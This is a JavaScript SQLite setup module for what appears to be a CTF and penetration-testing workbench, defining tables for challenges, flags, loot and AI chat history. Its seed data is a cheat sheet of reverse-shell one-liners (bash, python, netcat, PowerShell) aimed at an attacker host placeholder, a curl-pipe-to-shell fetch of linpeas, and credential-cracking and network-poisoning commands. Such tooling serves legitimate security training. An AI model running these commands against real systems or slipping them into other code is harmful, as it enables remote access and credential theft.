import Database from "better-sqlite3";
import { fileURLToPath } from "url";
import { dirname, join } from "path";
import { mkdirSync } from "fs";

const __dirname = dirname(fileURLToPath(import.meta.url));
const dataDir = join(__dirname, "..", "..", "..", "data");
mkdirSync(dataDir, { recursive: true });

const db = new Database(join(dataDir, "bruce-lab.db"));
db.pragma("journal_mode = WAL");
db.pragma("journal_size_limit = 5242880"); // cap WAL at 5MB
db.pragma("foreign_keys = ON");

db.exec(`
CREATE TABLE IF NOT EXISTS flags (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  flag TEXT NOT NULL,
  challenge TEXT DEFAULT '',
  platform TEXT DEFAULT '',
  points INTEGER DEFAULT 0,
  status TEXT DEFAULT 'solved',
  created_at TEXT DEFAULT (datetime('now'))
);

CREATE TABLE IF NOT EXISTS notes (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  challenge_id INTEGER,
  title TEXT DEFAULT '',
  body TEXT DEFAULT '',
  updated_at TEXT DEFAULT (datetime('now')),
  FOREIGN KEY (challenge_id) REFERENCES challenges(id) ON DELETE SET NULL
);

CREATE TABLE IF NOT EXISTS challenges (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  mode TEXT NOT NULL DEFAULT 'practice',
  title TEXT NOT NULL,
  platform TEXT DEFAULT '',
  category TEXT DEFAULT '',
  points INTEGER DEFAULT 0,
  status TEXT DEFAULT 'open',
  infra TEXT DEFAULT '',
  tags TEXT DEFAULT '[]',
  event_id INTEGER,
  official_flag_hash TEXT DEFAULT '',
  created_at TEXT DEFAULT (datetime('now'))
);

CREATE TABLE IF NOT EXISTS events (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  name TEXT NOT NULL,
  platform TEXT DEFAULT 'manual',
  url TEXT DEFAULT '',
  starts_at TEXT,
  ends_at TEXT,
  created_at TEXT DEFAULT (datetime('now'))
);

CREATE TABLE IF NOT EXISTS solutions (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  challenge_id INTEGER,
  title TEXT NOT NULL,
  platform TEXT DEFAULT '',
  category TEXT DEFAULT '',
  tags TEXT DEFAULT '[]',
  infra TEXT DEFAULT '',
  steps TEXT DEFAULT '[]',
  tools TEXT DEFAULT '[]',
  writeup TEXT DEFAULT '',
  embedding TEXT DEFAULT '',
  created_at TEXT DEFAULT (datetime('now')),
  FOREIGN KEY (challenge_id) REFERENCES challenges(id) ON DELETE SET NULL
);

CREATE TABLE IF NOT EXISTS automations (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  name TEXT NOT NULL,
  description TEXT DEFAULT '',
  steps TEXT DEFAULT '[]',
  created_at TEXT DEFAULT (datetime('now'))
);

CREATE TABLE IF NOT EXISTS submissions (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  challenge_id INTEGER,
  flag TEXT NOT NULL,
  correct INTEGER DEFAULT 0,
  created_at TEXT DEFAULT (datetime('now')),
  FOREIGN KEY (challenge_id) REFERENCES challenges(id) ON DELETE SET NULL
);

CREATE TABLE IF NOT EXISTS timeline (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  session_id TEXT NOT NULL,
  challenge_id INTEGER,
  command TEXT NOT NULL,
  created_at TEXT DEFAULT (datetime('now')),
  FOREIGN KEY (challenge_id) REFERENCES challenges(id) ON DELETE SET NULL
);

CREATE INDEX IF NOT EXISTS idx_timeline_session ON timeline(session_id);

CREATE TABLE IF NOT EXISTS session_challenge (
  session_id TEXT PRIMARY KEY,
  challenge_id INTEGER,
  FOREIGN KEY (challenge_id) REFERENCES challenges(id) ON DELETE SET NULL
);

CREATE TABLE IF NOT EXISTS loot (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  kind TEXT NOT NULL DEFAULT 'cred',
  label TEXT DEFAULT '',
  value TEXT NOT NULL,
  source TEXT DEFAULT '',
  created_at TEXT DEFAULT (datetime('now'))
);

CREATE TABLE IF NOT EXISTS snippets (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  category TEXT DEFAULT 'general',
  name TEXT NOT NULL,
  body TEXT NOT NULL,
  created_at TEXT DEFAULT (datetime('now'))
);

CREATE TABLE IF NOT EXISTS ai_messages (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  session_id TEXT NOT NULL,
  provider TEXT NOT NULL,
  role TEXT NOT NULL,
  content TEXT NOT NULL,
  created_at TEXT DEFAULT (datetime('now'))
);

CREATE INDEX IF NOT EXISTS idx_ai_messages_session ON ai_messages(session_id, provider);

CREATE TABLE IF NOT EXISTS ai_usage (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  provider TEXT NOT NULL,
  session_id TEXT DEFAULT '',
  prompt_tokens INTEGER DEFAULT 0,
  completion_tokens INTEGER DEFAULT 0,
  total_tokens INTEGER DEFAULT 0,
  created_at TEXT DEFAULT (datetime('now'))
);

CREATE VIRTUAL TABLE IF NOT EXISTS solutions_fts USING fts5(
  title, platform, category, tags, infra, writeup,
  content='solutions', content_rowid='id'
);

CREATE TRIGGER IF NOT EXISTS solutions_ai AFTER INSERT ON solutions BEGIN
  INSERT INTO solutions_fts(rowid, title, platform, category, tags, infra, writeup)
  VALUES (new.id, new.title, new.platform, new.category, new.tags, new.infra, new.writeup);
END;
CREATE TRIGGER IF NOT EXISTS solutions_ad AFTER DELETE ON solutions BEGIN
  INSERT INTO solutions_fts(solutions_fts, rowid, title, platform, category, tags, infra, writeup)
  VALUES ('delete', old.id, old.title, old.platform, old.category, old.tags, old.infra, old.writeup);
END;
CREATE TRIGGER IF NOT EXISTS solutions_au AFTER UPDATE ON solutions BEGIN
  INSERT INTO solutions_fts(solutions_fts, rowid, title, platform, category, tags, infra, writeup)
  VALUES ('delete', old.id, old.title, old.platform, old.category, old.tags, old.infra, old.writeup);
  INSERT INTO solutions_fts(rowid, title, platform, category, tags, infra, writeup)
  VALUES (new.id, new.title, new.platform, new.category, new.tags, new.infra, new.writeup);
END;

CREATE TABLE IF NOT EXISTS evidence (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  name TEXT NOT NULL,
  kind TEXT DEFAULT 'file',
  size INTEGER DEFAULT 0,
  sha256 TEXT DEFAULT '',
  md5 TEXT DEFAULT '',
  stored TEXT DEFAULT '',
  analysis TEXT DEFAULT '{}',
  created_at TEXT DEFAULT (datetime('now'))
);

CREATE TABLE IF NOT EXISTS machines (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  name TEXT NOT NULL,
  ip TEXT DEFAULT '',
  os TEXT DEFAULT '',
  status TEXT DEFAULT 'todo',
  notes TEXT DEFAULT '',
  created_at TEXT DEFAULT (datetime('now'))
);

CREATE TABLE IF NOT EXISTS flag_patterns (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  name TEXT NOT NULL UNIQUE,
  pattern TEXT NOT NULL,
  enabled INTEGER DEFAULT 1,
  created_at TEXT DEFAULT (datetime('now'))
);
`);

// migrations — add columns introduced after the initial schema
function ensureColumn(table, column, ddl) {
  const cols = db.prepare(`PRAGMA table_info(${table})`).all();
  if (!cols.some((c) => c.name === column)) db.exec(ddl);
}
ensureColumn(
  "challenges",
  "burp_notes",
  "ALTER TABLE challenges ADD COLUMN burp_notes TEXT DEFAULT ''"
);
ensureColumn(
  "challenges",
  "url",
  "ALTER TABLE challenges ADD COLUMN url TEXT DEFAULT ''"
);
ensureColumn(
  "challenges",
  "description",
  "ALTER TABLE challenges ADD COLUMN description TEXT DEFAULT ''"
);
ensureColumn(
  "challenges",
  "hints",
  "ALTER TABLE challenges ADD COLUMN hints TEXT DEFAULT '[]'"
);
// hard-CTF support: per-challenge flag regex, dependency chain, time tracking
ensureColumn(
  "challenges",
  "flag_pattern",
  "ALTER TABLE challenges ADD COLUMN flag_pattern TEXT DEFAULT ''"
);
ensureColumn(
  "challenges",
  "requires",
  "ALTER TABLE challenges ADD COLUMN requires TEXT DEFAULT '[]'"
);
ensureColumn(
  "challenges",
  "started_at",
  "ALTER TABLE challenges ADD COLUMN started_at TEXT"
);
ensureColumn(
  "challenges",
  "solved_at",
  "ALTER TABLE challenges ADD COLUMN solved_at TEXT"
);

// attempt log: wrong flags + failed payloads per challenge (injected into AI
// context so the model never suggests a dead end twice)
db.exec(`
CREATE TABLE IF NOT EXISTS attempts (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  challenge_id INTEGER NOT NULL,
  kind TEXT NOT NULL DEFAULT 'payload',
  value TEXT NOT NULL,
  created_at TEXT DEFAULT (datetime('now')),
  FOREIGN KEY (challenge_id) REFERENCES challenges(id) ON DELETE SET NULL
);
CREATE INDEX IF NOT EXISTS idx_attempts_challenge ON attempts(challenge_id);
`);
// soft delete: deleted_at marks a row as trashed (restore = NULL, purge = hard DELETE)
for (const t of [
  "challenges",
  "evidence",
  "flags",
  "loot",
  "notes",
  "solutions",
  "snippets",
]) {
  ensureColumn(t, "deleted_at", `ALTER TABLE ${t} ADD COLUMN deleted_at TEXT`);
}
// backfill url from infra text (e.g. "Docker Compose — http://localhost:5012 …")
{
  const need = db
    .prepare("SELECT id, infra FROM challenges WHERE url IS NULL OR url = ''")
    .all();
  const upd = db.prepare("UPDATE challenges SET url = ? WHERE id = ?");
  for (const r of need) {
    const m = String(r.infra || "").match(/https?:\/\/[^\s)\]"']+/i);
    if (m) upd.run(m[0].replace(/[.,;]+$/, ""), r.id);
  }
}

const seedAutomations = db.prepare("SELECT COUNT(*) AS c FROM automations").get();
if (seedAutomations.c === 0) {
  const stmt = db.prepare(
    "INSERT INTO automations (name, description, steps) VALUES (?, ?, ?)"
  );
  const insert = (...args) => stmt.run(...args);
  insert(
    "Full TCP scan",
    "Aggressive nmap scan with version detection",
    JSON.stringify(["nmap -sC -sV -p- -T4 {{TARGET}} -oN nmap_full.txt"])
  );
  insert(
    "Web content discovery",
    "Gobuster directory brute force",
    JSON.stringify([
      "gobuster dir -u http://{{TARGET}} -w /usr/share/wordlists/dirb/common.txt -t 40"
    ])
  );
  insert(
    "Linux privesc enum",
    "Basic local privilege escalation enumeration",
    JSON.stringify([
      "id; uname -a",
      "sudo -l 2>/dev/null || true",
      "find / -perm -4000 -type f 2>/dev/null | head -40",
      "ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null"
    ])
  );
  insert(
    "Windows privesc enum",
    "Basic Windows privilege escalation enumeration",
    JSON.stringify([
      "whoami /all",
      "systeminfo",
      "net user",
      "schtasks /query /fo LIST /v | findstr /i taskname"
    ])
  );
}

const seedSnippets = db.prepare("SELECT COUNT(*) AS c FROM snippets").get();
if (seedSnippets.c === 0) {
  const s = db.prepare(
    "INSERT INTO snippets (category, name, body) VALUES (?, ?, ?)"
  );
  const cats = [
    ["rev-shell", "bash TCP", "bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1"],
    [
      "rev-shell",
      "python",
      "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{{LHOST}}\",{{LPORT}}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"
    ],
    [
      "rev-shell",
      "nc mkfifo",
      "rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc {{LHOST}} {{LPORT}} > /tmp/f"
    ],
    [
      "rev-shell",
      "powershell",
      "$c=New-Object System.Net.Sockets.TCPClient('{{LHOST}}',{{LPORT}});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
    ],
    ["shell", "reverse shell listener", "nc -lvnp {{LPORT}}"],
    ["shell", "upload (python http)", "python3 -m http.server {{PORT}}"],
    ["shell", "pty upgrade", "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'"],
    ["enum", "full tcp scan", "nmap -sC -sV -p- -T4 {{TARGET}} -oN nmap_full.txt"],
    ["enum", "udp top 20", "nmap -sU --top-ports 20 {{TARGET}}"],
    ["enum", "gobuster dirs", "gobuster dir -u http://{{TARGET}} -w /usr/share/wordlists/dirb/common.txt -t 40"],
    ["enum", "nikto web", "nikto -h http://{{TARGET}}"],
    ["enum", "windows enum", "systeminfo & net user & net group \"Domain Admins\" /domain"],
    ["creds", "hashcat md5", "hashcat -m 0 {{HASH}} rockyou.txt"],
    ["creds", "hashcat ntlm", "hashcat -m 1000 {{HASH}} rockyou.txt"],
    ["creds", "john shadow", "john --wordlist=/usr/share/wordlists/rockyou.txt shadow.txt"],
    ["creds", "impacket-lookupsid", "impacket-lookupsid {{DOMAIN}}/{{USER}}:{{PASS}}@{{TARGET}}"],
    ["privesc", "sudo -l", "sudo -l"],
    ["privesc", "SUID find", "find / -perm -4000 -type f 2>/dev/null"],
    ["privesc", "cron list", "cat /etc/crontab; ls -la /etc/cron*"],
    ["privesc", "linpeas", "curl -L {{LHOST}}:{{PORT}}/linpeas.sh | sh"],
    ["web", "sqlmap basic", "sqlmap -u 'http://{{TARGET}}/?id=1' --batch --dbs"],
    ["web", "ffuf vhost", "ffuf -u http://{{TARGET}} -H 'Host: FUZZ' -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs {size}"],
    ["web", "jwt decode", "echo {{TOKEN}} | cut -d. -f2 | base64 -d"],
    ["network", "responder", "responder -I {{IFACE}} -wrf"],
    ["network", "smbclient list", "smbclient -L //{{TARGET}} -N"],
    ["network", "snmp walk", "snmpwalk -v2c -c public {{TARGET}}"]
  ];
  for (const [cat, name, body] of cats) s.run(cat, name, body);
}

export default db;

